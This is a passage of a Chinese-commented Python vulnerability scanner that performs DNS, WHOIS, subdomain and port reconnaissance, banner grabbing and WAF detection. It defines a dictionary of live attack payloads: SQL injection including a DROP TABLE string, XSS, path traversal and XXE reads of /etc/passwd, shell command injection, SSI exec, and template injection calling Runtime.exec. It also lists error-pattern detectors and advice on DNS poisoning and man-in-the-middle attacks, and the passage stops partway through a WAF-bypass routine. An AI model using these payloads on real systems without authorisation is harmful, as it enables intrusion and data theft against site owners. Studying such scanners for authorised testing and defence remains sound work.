    "<title>Index of", "<h1>Index of", "[DIR]", "[TO PARENT DIRECTORY]",

    "Directory listing for", "Folder Listing"

]



# 错误信息中的漏洞指示器（用于反向探测）

ERROR_VULN_INDICATORS = {

    "sql_errors": {

        "patterns": [

            r"SQL syntax.*MySQL", r"Warning.*mysql_.*", r"valid MySQL result",

            r"MySqlClient\.", r"PostgreSQL.*ERROR", r"Warning.*pg_.*",

            r"valid PostgreSQL result", r"Npgsql\.", r"ORA-[0-9]{5}",

            r"Oracle.*Error", r"Microsoft.*OLE DB.*Error",

            r"Microsoft.*ODBC.*Driver", r"ODBC SQL.*Driver",

            r"SQLServer.*JDBC", r"SqlException", r"SQLite/JDBCDriver",

            r"SQLite.Exception", r"System.Data.SQLite.SQLiteError",

            r"\[Microsoft\]\[ODBC", r"\[SQL Server\]", r"\[ODBC driver manager\]",

            r"Driver.*SQL.*Server", r"OLE DB.*SQL Server",

            r"SQLServer JDBC Driver", r"SqlClient.SqlError",

            r"Unclosed quotation mark", r"syntax error.*near",

            r"mysql_fetch_array\(", r"mysql_query\(", r"pg_query\(",

            r"sqlite_query\(", r"mssql_query\(", r"oci_parse\(",

        ],

        "vuln_type": "SQL Injection (错误型)",

        "severity": "高危",

        "cvss": 8.6,

        "description": "通过错误信息确认SQL注入漏洞"

    },

    "stack_trace_leak": {

        "patterns": [

            r"Traceback \(most recent call last\)",

            r"at .*\(.*:\d+\)", r"java\.lang\.",

            r"Exception in thread", r"Caused by:",

            r"in .* on line \d+", r"#\d+ .*\.rb:\d+",

            r"throw new \w+Exception", r"Fatal error:",

            r"Parse error:", r"Undefined index:",

            r"Undefined variable:", r"Call to undefined function",

            r"Stack trace:", r"ErrorException", r"RuntimeException",

            r"NullPointerException", r"ArrayIndexOutOfBoundsException",

            r"ClassNotFoundException", r"NoSuchMethodException",

            r"at com\.", r"at org\.", r"at net\.",

            r"in `/.*':", r"from /.*:", r"SyntaxError:",

            r"TypeError:", r"ReferenceError:", r"RangeError:",

        ],

        "vuln_type": "Information Disclosure - Stack Trace",

        "severity": "中危",

        "cvss": 5.3,

        "description": "应用程序泄露详细的堆栈跟踪信息"

    },

    "framework_tech_leak": {

        "patterns": [

            r"Apache Struts", r"Django", r"Flask", r"Rails", r"Laravel",

            r"Symfony", r"Spring Framework", r"ASP\.NET", r"Express",

            r"ThinkPHP", r"CodeIgniter", r"Zend Framework",

            r"drupal", r"joomla", r"wordpress", r"magento",

            r"phpBB", r"vBulletin", r"MediaWiki",

            r"nginx/[\d.]+", r"apache/[\d.]+", r"IIS/[\d.]+",

            r"tomcat/[\d.]+", r"jetty/[\d.]+", r"WebLogic",

            r"JBoss", r"WebSphere", r"GlassFish",

        ],

        "vuln_type": "Information Disclosure - Framework Detection",

        "severity": "低危",

        "cvss": 3.7,

        "description": "通过错误信息泄露框架和中间件版本"

    },

    "path_disclosure": {

        "patterns": [

            r"[C-Z]:\\\\.*\.py", r"/home/[^/]+/.*\.py",

            r"/var/www/.*", r"/usr/share/.*",

            r"/opt/.*", r"/app/.*", r"/web/.*",

            r"[C-Z]:\\\\.*\.php", r"/home/[^/]+/.*\.php",

            r"/var/www/html/.*", r"/srv/www/.*",

            r"[C-Z]:\\\\.*\.jsp", r"/usr/local/.*",

            r"/data/.*", r"/www/.*", r"/htdocs/.*",

        ],

        "vuln_type": "Information Disclosure - Path Traversal",

        "severity": "中危",

        "cvss": 5.3,

        "description": "通过错误信息泄露服务器文件路径"

    },

    "xxe_errors": {

        "patterns": [

            r"XML.*external entity", r"XML.*EntityReference",

            r"DOCTYPE.*not allowed", r"xml.*parse.*error",

            r"external entity.*declared", r"Entity \".*\" not defined",

            r"XML.*parser.*error", r"SAXParseException",

            r"DocumentBuilder", r"XMLReader",

        ],

        "vuln_type": "XML External Entity (XXE)",

        "severity": "高危",

        "cvss": 8.0,

        "description": "通过错误信息确认XXE漏洞"

    },

    "deserialization_errors": {
        "patterns": [
            r"java\.io\.(Object|Write)Stream", r"SerializationException",
            r"ObjectInputStream", r"UnserializableException",
            r"deserialize", r"unserialize\(",
            r"pickle\.(loads|load)", r"yaml\.load",
            r"JSONDecoder", r"marshal\.loads",
        ],
        "vuln_type": "Insecure Deserialization",
        "severity": "高危",
        "cvss": 8.5,
        "description": "通过错误信息确认反序列化漏洞"
    },
    "ssti_errors": {
        "patterns": [
            r"TemplateSyntaxError", r"jinja2\.exceptions",
            r"TemplateDoesNotExist", r"Velocity\.Exception",
            r"Freemarker", r"Thymeleaf", r"Mustache\.js",
            r"Template render error", r"template.*error",
            r"Jinja2", r"Twig_Error", r"Smarty error",
        ],
        "vuln_type": "Server-Side Template Injection (SSTI)",
        "severity": "高危",
        "cvss": 8.0,
        "description": "通过错误信息确认服务端模板注入漏洞"
    },
    "xpath_errors": {
        "patterns": [
            r"XPathException", r"XPath syntax error",
            r"Invalid XPath expression", r"msxml\.dll",
            r"System\.Xml\.XPath", r"DOMXPath",
            r"SimpleXMLElement", r"XPathEvalError",
        ],
        "vuln_type": "XPath Injection",
        "severity": "高危",
        "cvss": 7.5,
        "description": "通过错误信息确认XPath注入漏洞"
    },
    "ldap_errors": {
        "patterns": [
            r"LDAP error", r"LDAPException",
            r"Invalid DN syntax", r"ldap_search",
            r"DirectoryServices\.Protocols",
            r"System\.DirectoryServices",
            r"LDAP_", r"ldap_bind",
        ],
        "vuln_type": "LDAP Injection",
        "severity": "高危",
        "cvss": 7.5,
        "description": "通过错误信息确认LDAP注入漏洞"
    },
    "ssi_errors": {
        "patterns": [
            r"SSI error", r"Server Side Include",
            r"unable to include", r"#exec error",
            r"mod_include", r"SSI.*disabled",
        ],
        "vuln_type": "Server-Side Include Injection",
        "severity": "高危",
        "cvss": 7.5,
        "description": "通过错误信息确认SSI注入漏洞"
    },
    "nosql_errors": {
        "patterns": [
            r"MongoError", r"MongoServerError",
            r"SyntaxError.*JSON", r"BSONObj",
            r"RedisException", r"WRONGTYPE",
            r"MongoDB::", r"MongooseError",
            r"neo4j\.exception", r"Neo.ClientError",
            r"CassandraInvalidQueryException",
        ],
        "vuln_type": "NoSQL Injection",
        "severity": "高危",
        "cvss": 7.5,
        "description": "通过错误信息确认NoSQL注入漏洞"
    },
    "cors_misconfig": {
        "patterns": [
            r"Access-Control-Allow-Origin.*\*",
            r"Access-Control-Allow-Credentials.*true",
            r"CORS policy", r"cross-origin.*blocked",
        ],
        "vuln_type": "CORS Misconfiguration",
        "severity": "中危",
        "cvss": 5.4,
        "description": "CORS配置不当，可能导致跨域数据窃取"
    },
    "open_redirect": {
        "patterns": [
            r"Redirecting to", r"302 Found",
            r"Object moved to", r"Location:.*http",
        ],
        "vuln_type": "Open Redirect",
        "severity": "低危",
        "cvss": 3.5,
        "description": "可能存在开放重定向漏洞"
    },
}



# 反向探测触发payload（用于诱发错误响应）

ERROR_TRIGGER_PAYLOADS = {
    "sqli": [
        "'", "\"", "'; DROP TABLE users--", "' UNION SELECT NULL--", "1/0", "'||'",
        "' AND 1=1--", "' AND 1=2--", "' OR '1'='1", "' OR 1=1#",
        "1' AND sleep(5)--", "1; WAITFOR DELAY '0:0:5'--",
        "' AND (SELECT COUNT(*) FROM users)>0--",
    ],
    "xss": [
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)",
        "'\"><script>alert(1)</script>", "<svg onload=alert(1)>", "<body onload=alert(1)>",
        "'><img src=x onerror=alert(1)>", "\"<script>alert(1)</script>",
    ],
    "path_traversal": [
        "../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "....//....//etc/passwd",
        "/etc/passwd", "..%252f..%252f..%252fetc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
        "....\\....\\....\\windows\\win.ini",
    ],
    "command_injection": [
        ";id", "|whoami", "&&dir", "`cat /etc/passwd`", "$(whoami)",
        "; sleep 5", "| ping -c 5 127.0.0.1", "& whoami &",
        "a;id", "a|id", "a&&id", "a||id",
    ],
    "xxe": [
        "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"file:///etc/passwd\">]><root>&test;</root>",
    ],
    "ssi": [
        "<!--#exec cmd=\"id\"-->", "<!--#include file=\"/etc/passwd\"-->",
        "<!--#echo var=\"DOCUMENT_ROOT\"-->",
    ],
    "template_injection": [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "${{7*7}}",
        "{{config}}", "{{self}}", "{{7*'7'}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
    ],
    "ldap_injection": [
        "*)(uid=*))(|(uid=*", "*()|&*",
        "admin)(&)", "*))(|(uid=*)",
    ],
    "xpath_injection": [
        "' or '1'='1", "' or ''='", "1 or 1=1",
        "' or 'a'='a", "') or ('1'='1",
    ],
    "no_sql": [
        "{$ne: null}", "{$gt: ''}", "' || '1'=='1",
        "{\"$ne\": null}", "{\"$gt\": \"\"}",
    ],
    "header_injection": [
        "%0d%0aX-Injected: test", "\r\nX-Injected: test",
        "%0aX-Injected: test", "%0dX-Injected: test",
    ],
    "smuggling": [
        "Content-Length: 0\r\n\r\nGET /admin HTTP/1.1",
    ],
}



# ---------- 扫描引擎类（增强版，带日志回调） ----------

class AdvancedDomainScanner:

    def __init__(self, domain, deep_mode=False, log_callback=None, stop_event=None):

        self.domain = domain

        self.deep_mode = deep_mode

        self.log_callback = log_callback or (lambda msg: None)

        # 停止事件：主线程调用 set() 即可请求停止

        self.stop_event = stop_event or threading.Event()

        self._stopped = False

        self.results = {

            "domain": domain,

            "ip": None,

            "dns_records": {},

            "whois": {},

            "open_ports": [],

            "subdomains": [],

            "http_info": {},

            "waf": {"detected": False, "type": None, "bypass_suggestions": []},

            "vulnerabilities": [],

            "deep_scan_results": {},

            "exploit_steps": []

        }

        self.session = requests.Session()

        self.session.verify = False

        self.session.timeout = 10

        self._log("扫描引擎初始化完成")



    def is_stopped(self):

        """检查是否已被请求停止"""

        return self.stop_event.is_set()



    def _log(self, msg, level="INFO"):

        self.log_callback(f"[{level}] {msg}")



    def _add_vulnerability(self, vuln):
        """统一漏洞添加入口 - 自动去重(按type+url+param组合判断)"""
        if not vuln or not isinstance(vuln, dict):
            return False
        vulns = self.results["vulnerabilities"]
        v_type = vuln.get("type", "")
        v_url = vuln.get("url", "")
        v_param = vuln.get("param", "")
        v_title = vuln.get("title", "")
        v_evidence = vuln.get("evidence", "") or vuln.get("proof", "") or vuln.get("payload", "")
        # 组合键: type+url+param 优先; 若有title则用 type+title
        for existing in vulns:
            e_type = existing.get("type", "")
            e_url = existing.get("url", "")
            e_param = existing.get("param", "")
            e_title = existing.get("title", "")
            # 同一类型+同一URL+同一参数 视为重复
            if v_type and v_type == e_type and v_url == e_url and v_param == e_param:
                # 合并evidence信息(保留更长的)
                if v_evidence and len(str(v_evidence)) > len(str(existing.get("evidence", "") or existing.get("proof", "") or "")):
                    existing["evidence"] = v_evidence
                return False
            # 同一title+同一类型 视为重复(WHOIS等无URL场景)
            if v_title and v_title == e_title and v_type == e_type:
                return False
        vulns.append(vuln)
        return True



    def resolve_ip(self):

        try:

            ip = socket.gethostbyname(self.domain)

            self.results["ip"] = ip

            self._log(f"IP地址: {ip}")

            return ip

        except Exception as e:

            self._log(f"IP解析失败: {e}", "ERROR")

            return None



    def get_dns_records(self):

        if dns is None:

            self._log("DNS模块未安装，跳过DNS解析", "WARN")

            return {}

        record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA']

        for rtype in record_types:

            try:

                answers = dns.resolver.resolve(self.domain, rtype)

                self.results["dns_records"][rtype] = [str(r) for r in answers]

                self._log(f"DNS {rtype}: {', '.join(self.results['dns_records'][rtype])}")

            except Exception:

                self.results["dns_records"][rtype] = []

        return self.results["dns_records"]



    def get_whois(self):
        """增强WHOIS模块 - 多源查询(本地库+RDAP)+安全分析"""
        self._log("开始WHOIS信息收集...")
        if self.is_stopped():
            return {}

        whois_data = {}
        # 方式1: 优先使用RDAP (HTTP API, 无需依赖, 覆盖广)
        try:
            whois_data = self._rdap_lookup(self.domain)
            if whois_data:
                self._log("WHOIS: 通过RDAP获取成功")
        except Exception as e:
            self._log(f"RDAP查询失败: {e}", "WARN")

        # 方式2: 本地python-whois库作为补充
        if (not whois_data or not whois_data.get("registrar")) and whois is not None:
            try:
                w = whois.whois(self.domain)
                if w and w.domain_name:
                    lib_data = {
                        "registrar": w.registrar,
                        "creation_date": self._fmt_date(w.creation_date),
                        "expiration_date": self._fmt_date(w.expiration_date),
                        "updated_date": self._fmt_date(w.updated_date),
                        "name_servers": self._norm_ns(w.name_servers),
                        "emails": self._norm_list(w.emails),
                        "registrant": getattr(w, 'registrant', None) or getattr(w, 'org', None),
                        "registrant_country": getattr(w, 'country', None),
                        "status": self._norm_list(w.status),
                        "dnssec": getattr(w, 'dnssec', None),
                    }
                    # 合并: RDAP缺失的字段用本地库补全
                    for k, v in lib_data.items():
                        if not whois_data.get(k) and v:
                            whois_data[k] = v
                    self._log("WHOIS: 通过python-whois库补充成功")
            except Exception as e:
                self._log(f"python-whois查询失败: {e}", "WARN")

        if not whois_data:
            self._log("WHOIS查询失败: 所有方式均无结果", "WARN")
            self.results["whois"] = {}
            return {}

        # 安全分析
        security_analysis = self._analyze_whois_security(whois_data)
        whois_data["security_analysis"] = security_analysis

        self.results["whois"] = whois_data
        self._log(f"WHOIS完成: 注册商={whois_data.get('registrar', 'N/A')}, "
                 f"创建={whois_data.get('creation_date', 'N/A')}")

        # 可疑发现写入漏洞列表
        if security_analysis.get("suspicious"):
            for issue in security_analysis.get("issues", []):
                self._add_vulnerability({
                    "type": "WHOIS信息异常",
                    "severity": issue["severity"],
                    "title": issue["title"],
                    "description": issue["description"],
                    "evidence": issue.get("evidence", ""),
                    "exploit_steps": issue.get("exploit_steps", []),
                })

        return whois_data

    def _rdap_lookup(self, domain):
        """通过RDAP HTTP API查询WHOIS信息(免依赖)"""
        # 1. 获取RDAP服务器
        rdap_url = None
        try:
            r = self.session.get(
                f"https://rdap.org/domain/{domain}",
                timeout=8, allow_redirects=True
            )
            if r.status_code == 200:
                data = r.json()
                rdap_url = r.url
                return self._parse_rdap(data)
        except Exception:
            pass

        # 2. 尝试IANA bootstrap
        try:
            tld = domain.split('.')[-1]
            r = self.session.get(
                f"https://rdap.iana.org/{tld}.json",
                timeout=8
            )
            if r.status_code == 200:
                data = r.json()
                services = data.get("services", [])
                if services:
                    for svc in services:
                        if len(svc) >= 2 and tld in svc[0]:
                            for url in svc[1]:
                                try:
                                    rr = self.session.get(
                                        f"{url}domain/{domain}",
                                        timeout=8
                                    )
                                    if rr.status_code == 200:
                                        return self._parse_rdap(rr.json())
                                except Exception:
                                    continue
        except Exception:
            pass

        return {}

    def _parse_rdap(self, data):
        """解析RDAP JSON响应"""
        result = {
            "registrar": None,
            "creation_date": None,
            "expiration_date": None,
            "updated_date": None,
            "name_servers": [],
            "emails": [],
            "registrant": None,
            "registrant_country": None,
            "status": [],
            "dnssec": None,
            "rdap_source": True,
        }

        # entities中找registrar
        for ent in data.get("events", []):
            action = ent.get("eventAction", "")
            date = ent.get("eventDate", "")
            if action == "registration":
                result["creation_date"] = date
            elif action == "expiration":
                result["expiration_date"] = date
            elif action == "last changed":
                result["updated_date"] = date

        for ent in data.get("entities", []):
            roles = ent.get("roles", [])
            vcard = ent.get("vcardArray", [])
            handle = ent.get("handle", "")
            # registrar
            if "registrar" in roles:
                if vcard and len(vcard) > 1:
                    for item in vcard[1]:
                        if item[0] == "fn":
                            result["registrar"] = item[3]
                            break
            # registrant
            if "registrant" in roles:
                if vcard and len(vcard) > 1:
                    for item in vcard[1]:
                        if item[0] == "fn":
                            result["registrant"] = item[3]
                        elif item[0] == "adr":
                            try:
                                result["registrant_country"] = item[3]["cc"]
                            except Exception:
                                pass
            # 提取邮箱
            if vcard and len(vcard) > 1:
                for item in vcard[1]:
                    if item[0] == "email" and item[3]:
                        result["emails"].append(item[3])

        # nameservers
        for ns in data.get("nameservers", []):
            ldh = ns.get("ldhName")
            if ldh:
                result["name_servers"].append(ldh.lower())

        # status
        result["status"] = data.get("status", []) or []

        # secureDNS
        dnssec = data.get("secureDNS", {})
        if dnssec:
            result["dnssec"] = "已启用" if dnssec.get("delegationSigned") else "未启用"

        return result

    def _fmt_date(self, d):
        """格式化日期"""
        if not d:
            return None
        if isinstance(d, list):
            d = d[0] if d else None
        return str(d) if d else None

    def _norm_ns(self, ns):
        """归一化NS列表"""
        if not ns:
            return []
        if isinstance(ns, str):
            return [ns.lower()]
        return [n.lower() if isinstance(n, str) else str(n).lower() for n in ns]

    def _norm_list(self, val):
        """归一化列表字段"""
        if not val:
            return []
        if isinstance(val, str):
            return [val]
        return list(val)

    def _analyze_whois_security(self, data):
        """基于WHOIS信息进行安全分析"""
        analysis = {
            "suspicious": False,
            "risk_level": "低",
            "issues": [],
            "domain_age_days": None,
            "privacy_protected": False,
            "dnssec_enabled": False,
        }

        import datetime as _dt

        # 1. 域名年龄分析
        creation = data.get("creation_date")
        if creation:
            try:
                # 兼容多种日期格式
                date_str = str(creation).split("T")[0].split(" ")[0]
                for fmt in ("%Y-%m-%d", "%Y/%m/%d", "%d-%b-%Y", "%Y.%m.%d"):
                    try:
                        cdate = _dt.datetime.strptime(date_str, fmt)
                        break
                    except Exception:
                        continue
                else:
                    cdate = None

                if cdate:
                    age_days = (_dt.datetime.now() - cdate).days
                    analysis["domain_age_days"] = age_days
                    if age_days < 30:
                        analysis["suspicious"] = True
                        analysis["risk_level"] = "高"
                        analysis["issues"].append({
                            "severity": "高危",
                            "title": "新注册域名(不足30天)",
                            "description": f"域名注册仅 {age_days} 天, 新注册域名常被用于钓鱼/恶意活动",
                            "evidence": f"创建日期: {creation}",
                            "exploit_steps": [
                                "1. 结合其他扫描结果综合判断",
                                "2. 使用工具: whois " + self.domain,
                                "3. 查询威胁情报: https://www.virustotal.com/gui/domain/" + self.domain,
                                "4. 检查域名历史: https://archive.org/web/web.ftsdb/" + self.domain,
                            ],
                        })
                    elif age_days < 90:
                        analysis["suspicious"] = True
                        analysis["risk_level"] = "中"
                        analysis["issues"].append({
                            "severity": "中危",
                            "title": "近期注册域名(不足90天)",
                            "description": f"域名注册 {age_days} 天, 需关注其用途",
                            "evidence": f"创建日期: {creation}",
                        })
            except Exception:
                pass

        # 2. 即将过期检测
        expiration = data.get("expiration_date")
        if expiration:
            try:
                date_str = str(expiration).split("T")[0].split(" ")[0]
                edate = _dt.datetime.strptime(date_str, "%Y-%m-%d")
                days_left = (edate - _dt.datetime.now()).days
                if days_left < 0:
                    analysis["suspicious"] = True
                    analysis["issues"].append({
                        "severity": "中危",
                        "title": "域名已过期",
                        "description": f"域名已于 {-days_left} 天前过期",
                        "evidence": f"过期日期: {expiration}",
                    })
                elif days_left < 30:
                    analysis["issues"].append({
                        "severity": "低危",
                        "title": "域名即将过期",
                        "description": f"域名将在 {days_left} 天后过期",
                        "evidence": f"过期日期: {expiration}",
                    })
            except Exception:
                pass

        # 3. 隐私保护检测
        emails = data.get("emails", []) or []
        registrant = str(data.get("registrant", "") or "")
        privacy_keywords = ["privacy", "redacted", "whoisguard", "domainsbyproxy",
                           "withheld", "data protected", "privacy service",
                           "注册信息保护", "隐私保护"]
        for kw in privacy_keywords:
            if kw.lower() in registrant.lower() or any(kw.lower() in str(e).lower() for e in emails):
                analysis["privacy_protected"] = True
                break
        if analysis["privacy_protected"]:
            analysis["issues"].append({
                "severity": "信息",
                "title": "WHOIS隐私保护已启用",
                "description": "注册人使用了隐私保护服务, 实际注册人信息被隐藏",
                "evidence": f"registrant: {registrant}",
            })

        # 4. DNSSEC检测
        dnssec = data.get("dnssec")
        if dnssec and "已启用" in str(dnssec):
            analysis["dnssec_enabled"] = True
        elif dnssec:
            analysis["issues"].append({
                "severity": "低危",
                "title": "未启用DNSSEC",
                "description": "域名未启用DNSSEC, 存在DNS欺骗风险",
                "exploit_steps": [
                    "1. 使用 dnsrecon 检测: dnsrecon -d " + self.domain + " -t std",
                    "2. DNS缓存投毒攻击测试",
                    "3. 中间人攻击场景下的DNS劫持",
                ],
            })

        # 5. 注册商异常
        registrar = str(data.get("registrar", "") or "")
        suspicious_registrars = ["namecheap", "godaddy", "cloudflare", "tucows"]
        free_tlds = [".tk", ".ml", ".ga", ".cf", ".gq"]
        if any(tld in self.domain.lower() for tld in free_tlds):
            analysis["suspicious"] = True
            analysis["risk_level"] = "中"
            analysis["issues"].append({
                "severity": "中危",
                "title": "免费TLD域名",
                "description": "使用了免费顶级域名, 常被用于恶意用途",
                "evidence": f"domain: {self.domain}",
            })

        return analysis



    def enumerate_subdomains(self, wordlist=None):

        if wordlist is None:

            wordlist = SUBDOMAIN_WORDLIST

        found = []

        self._log(f"开始子域名枚举 (共 {len(wordlist)} 个)...")

        

        def check_sub(sub):

            sub_domain = f"{sub}.{self.domain}"

            try:

                socket.gethostbyname(sub_domain)

                return sub_domain

            except:

                return None

        

        with ThreadPoolExecutor(max_workers=20) as executor:

            futures = {executor.submit(check_sub, sub): sub for sub in wordlist}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found.append(result)

                    self._log(f"发现子域名: {result}")

        

        self.results["subdomains"] = found

        self._log(f"子域名枚举完成，共发现 {len(found)} 个")

        return found



    def scan_ports(self, ports=None, timeout=2):

        if ports is None:

            ports = COMMON_PORTS

        self._log(f"开始端口扫描 (共 {len(ports)} 个端口)...")

        open_ports = []

        ip = self.results.get("ip") or self.resolve_ip()

        if not ip:

            return []

        

        def check_port(port):

            try:

                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

                sock.settimeout(timeout)

                result = sock.connect_ex((ip, port))

                sock.close()

                if result == 0:

                    banner = self._get_banner(ip, port)

                    return {"port": port, "service": self._guess_service(port), "banner": banner}

            except:

                pass

            return None

        

        with ThreadPoolExecutor(max_workers=50) as executor:

            futures = {executor.submit(check_port, port): port for port in ports}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    open_ports.append(result)

                    self._log(f"端口 {result['port']} 开放 (服务: {result['service']})")

        

        self.results["open_ports"] = open_ports

        self._log(f"端口扫描完成，发现 {len(open_ports)} 个开放端口")

        return open_ports



    def _get_banner(self, ip, port, timeout=3):
        """增强Banner抓取 - HTTP/非HTTP服务分别处理"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((ip, port))

            # HTTP端口发送HTTP请求
            if port in [80, 443, 8080, 8443, 8000, 8888, 9000, 3000, 5000]:
                sock.send(b"GET / HTTP/1.0\r\nHost: " + self.domain.encode() + b"\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
                banner = sock.recv(4096).decode('utf-8', errors='ignore').strip()
                sock.close()
                # 提取Server头和X-Powered-By
                server = ""
                xpb = ""
                for line in banner.split('\n'):
                    if line.lower().startswith('server:'):
                        server = line.split(':', 1)[1].strip()
                    elif line.lower().startswith('x-powered-by:'):
                        xpb = line.split(':', 1)[1].strip()
                result = banner[:300]
                if server:
                    result = f"[Server: {server}] " + result
                if xpb:
                    result = f"[X-Powered-By: {xpb}] " + result
                return result
            else:
                # 非HTTP端口: 先被动接收, 再主动探测
                try:
                    sock.settimeout(1.5)
                    banner = sock.recv(1024).decode('utf-8', errors='ignore').strip()
                    if banner:
                        sock.close()
                        return banner[:200]
                except:
                    pass
                # 主动发送探测
                probes = [b"\r\n", b"HELP\r\n", b"INFO\r\n", b"\x00", b"GET / HTTP/1.0\r\n\r\n"]
                for probe in probes:
                    try:
                        sock.send(probe)
                        banner = sock.recv(1024).decode('utf-8', errors='ignore').strip()
                        if banner:
                            sock.close()
                            return banner[:200]
                    except:
                        continue
                sock.close()
        except:
            return None
        return None

    def _guess_service(self, port):
        """端口服务识别 - 扩展指纹库"""
        services = {21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",53:"DNS",80:"HTTP",110:"POP3",
                    111:"RPC",135:"MSRPC",139:"NetBIOS",143:"IMAP",443:"HTTPS",445:"SMB",
                    993:"IMAPS",995:"POP3S",1723:"PPTP",3306:"MySQL",3389:"RDP",5900:"VNC",
                    8080:"HTTP-Alt",8443:"HTTPS-Alt",
                    # 新增端口指纹
                    6379:"Redis",27017:"MongoDB",9200:"Elasticsearch",5601:"Kibana",
                    11211:"Memcached",61616:"ActiveMQ",9092:"Kafka",2181:"ZooKeeper",
                    5432:"PostgreSQL",1521:"Oracle",1433:"MSSQL",8500:"Consul",
                    2375:"Docker",2376:"Docker-TLS",10250:"Kubernetes",6443:"K8s-API",
                    9000:"PHP-FastCGI",8888:"HTTP-Alt",3000:"Node.js",5000:"Flask",
                    8000:"Django",8800:"HTTP-Alt",10000:"Webmin",5984:"CouchDB",
                    7474:"Neo4j",8086:"InfluxDB",9300:"ES-Transport",
                    15672:"RabbitMQ",5672:"AMQP",9042:"Cassandra",7000:"Cassandra",
                    8081:"HTTP-Alt",9418:"Git",69:"TFTP",123:"NTP",161:"SNMP",
                    162:"SNMP-Trap",389:"LDAP",636:"LDAPS",88:"Kerberos",464:"Kpasswd",
                    2049:"NFS",873:"Rsync",514:"Syslog",9090:"Prometheus",
                    3000:"Grafana",4317:"OTLP",4318:"OTLP-HTTP"}
        return services.get(port, "Unknown")

    def _identify_service_from_banner(self, banner, port):
        """基于Banner深度识别服务和版本"""
        if not banner:
            return None
        b = banner.lower()
        # SSH
        if b.startswith('ssh-'):
            return {"service": "SSH", "version": banner.split('-')[2] if len(banner.split('-')) > 2 else "",
                    "risk": "低" if "openssh" in b else "中"}
        # FTP
        if b.startswith('220') and ('ftp' in b or 'vsftpd' in b or 'proftpd' in b or 'pure-ftpd' in b):
            ver = ""
            if 'vsftpd' in b: ver = b.split('vsftpd')[1].split()[0] if 'vsftpd' in b else ""
            elif 'proftpd' in b: ver = b.split('proftpd')[1].split()[0] if 'proftpd' in b else ""
            return {"service": "FTP", "version": ver, "risk": "中"}
        # SMTP
        if b.startswith('220') and ('smtp' in b or 'postfix' in b or 'sendmail' in b or 'exim' in b):
            return {"service": "SMTP", "version": "", "risk": "低"}
        # MySQL
        if banner.startswith('\x00\x00\x00') or 'mysql' in b[:20]:
            return {"service": "MySQL", "version": "", "risk": "中"}
        # Redis
        if 'redis' in b and 'role' not in b:
            return {"service": "Redis", "version": "", "risk": "高(未授权)"}
        # MongoDB
        if 'mongodb' in b or len(banner) > 0 and banner[0:4] == '\x00\x00\x00\xa2':
            return {"service": "MongoDB", "version": "", "risk": "高(未授权)"}
        # HTTP
        if b.startswith('http/') or 'server:' in b:
            server = ""
            if 'server:' in b:
                server = b.split('server:')[1].split('\n')[0].strip()
            return {"service": "HTTP", "version": server, "risk": "低"}
        return None



    def fetch_http_info(self):

        self._log("开始HTTP信息收集...")

        info = {}

        for scheme in ["https", "http"]:

            if self.is_stopped():

                self._log("HTTP信息收集被中止", "WARN")

                break

            url = f"{scheme}://{self.domain}"

            try:

                resp = self.session.get(url, timeout=10, allow_redirects=True)

                info[scheme] = {

                    "status_code": resp.status_code,

                    "server": resp.headers.get("Server", "N/A"),

                    "content_type": resp.headers.get("Content-Type", "N/A"),

                    "title": self._extract_title(resp.text),

                    "headers": dict(resp.headers),

                    "final_url": resp.url

                }

                self._log(f"{scheme.upper()} 状态码: {resp.status_code}, Server: {resp.headers.get('Server', 'N/A')}")

                break

            except requests.exceptions.SSLError:

                self._log(f"{scheme.upper()} SSL证书错误，尝试跳过验证", "WARN")

                continue

            except Exception as e:

                self._log(f"{scheme.upper()} 连接失败: {e}", "WARN")

                continue

        self.results["http_info"] = info

        return info



    def _extract_title(self, html):

        import re

        match = re.search(r'<title>(.*?)</title>', html, re.IGNORECASE | re.DOTALL)

        return match.group(1).strip() if match else "N/A"



    def detect_waf(self):

        self._log("开始WAF指纹识别...")

        if self.is_stopped():

            self._log("WAF检测被中止", "WARN")

            self.results["waf"]["detected"] = False

            return self.results["waf"]

        

        waf_signatures = {

            "CloudFlare": ["cf-ray", "cf-cache-status", "__cfduid"],

            "AWS WAF": ["x-amzn-RequestId", "x-amz-cf-id"],

            "Akamai": ["akamai-transformed", "x-akamai-transformed"],

            "Imperva": ["x-iinfo", "X-Iinfo"],

            "F5 BIG-IP": ["X-Cnection", "X-Server-IP"],

            "ModSecurity": ["X-Mod-Security", "ModSecurity"],

            "Nginx+ModSec": ["X-Protected-By"],

            "Sucuri": ["X-Sucuri-ID", "x-sucuri-cache"],

            "Wordfence": ["X-Wf-", "wordfence"],

            "Barracuda": ["barracuda_"],

            "Fortinet": ["FORTIGATE"],

        }

        detected = []

        http_info = self.results.get("http_info", {})

        if http_info:

            scheme = next(iter(http_info))

            test_url = f"{scheme}://{self.domain}/this-path-does-not-exist-12345"

        else:

            test_url = f"https://{self.domain}/this-path-does-not-exist-12345"

        

        try:

            resp = self.session.get(test_url, timeout=10)

            headers = resp.headers

            for waf, signatures in waf_signatures.items():

                for sig in signatures:

                    if any(sig.lower() in k.lower() for k in headers.keys()):

                        detected.append(waf)

                        break

            if "waf" in resp.text.lower() or "blocked" in resp.text.lower():

                detected.append("疑似WAF拦截（页面内容）")

        except Exception as e:

            self._log(f"WAF检测请求失败: {e}", "WARN")

        

        if detected:

            self.results["waf"]["detected"] = True

            self.results["waf"]["type"] = list(set(detected))

            self._log(f"检测到WAF: {', '.join(self.results['waf']['type'])}")

            self.results["waf"]["bypass_suggestions"] = self._generate_waf_bypass_tips()

        else:

            self.results["waf"]["detected"] = False

            self._log("未检测到明显WAF特征")

        return self.results["waf"]



    def _generate_waf_bypass_tips(self):

        tips = []

        waf_types = self.results["waf"].get("type", [])

